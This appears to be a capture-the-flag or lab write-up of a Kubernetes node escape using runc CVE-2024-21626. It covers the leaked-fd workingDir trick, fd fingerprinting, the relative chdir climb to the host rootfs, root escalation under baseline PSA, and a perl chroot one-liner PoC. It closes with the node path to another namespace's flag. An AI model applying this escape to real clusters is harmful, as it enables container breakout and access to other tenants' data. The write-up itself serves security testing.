# i002 - Node escape via CVE-2024-21626 (runc leaked-fd, "Leaky Vessels"), k8s-28

## Environment
- Server: Kubernetes v1.27.3, namespace attacker-ns, identity system:serviceaccount:attacker-ns:attacker-sa
- Container runtime on node cve-k8s-28-node-evasion-worker2: containerd, overlayfs snapshotter, cgroup v2
- Baseline PSA enforced; runAsUser:0 accepted; privileged/hostPath/hostNetwork/non-default caps rejected

## Vulnerability / primitive
runc (as used by containerd CRI) leaks an internal directory fd into `runc init` and applies the
container's `workingDir` (OCI process.cwd) after the leak. Setting a pod container's
`spec.containers[].workingDir: /proc/self/fd/7` makes runc chdir to a host directory
(fd 7 = the host cgroup2 root /sys/fs/cgroup) that is OUTSIDE the container rootfs.
- fd fingerprinting: workingDir /proc/self/fd/3,4,5,8,9,10 -> "mkdir ... not a directory";
  6,11,12 -> "no such file or directory"; 7 -> container starts and its cwd is a host directory.
- Inside, `getcwd()` fails with ENOENT (cwd not reachable from the container root), and a *relative*
  `chdir("..")` (perl, not shell logical cd) climbs: host cgroup2 root (dev 30) -> dev 120 ino 2
  -> dev 120 ino 1 -> node rootfs (dev 78, /var/lib/kubelet present, /etc/hostname =
  cve-k8s-28-node-evasion-worker).

## Escalation
Container `securityContext.runAsUser: 0` is allowed by baseline PSA; it yields
CapEff=0x00000000a80425fb (default docker caps incl. CAP_SYS_CHROOT, CAP_DAC_OVERRIDE).
From the escaped cwd, `chroot(".")` + `chdir("/")` gives a full root shell on the node filesystem.

PoC (exec'd inside the pod):
  perl -e 'chdir("/proc/self/cwd"); chdir("..") for 1..3; chroot("."); chdir("/"); system("...")'

## Flag
Node path /run/containerd/io.containerd.runtime.v2.task/k8s.io/cd7d98f8a8f99e78dfe8039ceac7aca0a6888e00025d1c5df0f59ec313c31fb9/rootfs/flag.txt
(this is the rootfs of pod flag-holder / container server in namespace secure-ns, running on this node)

  flag{<redacted>}
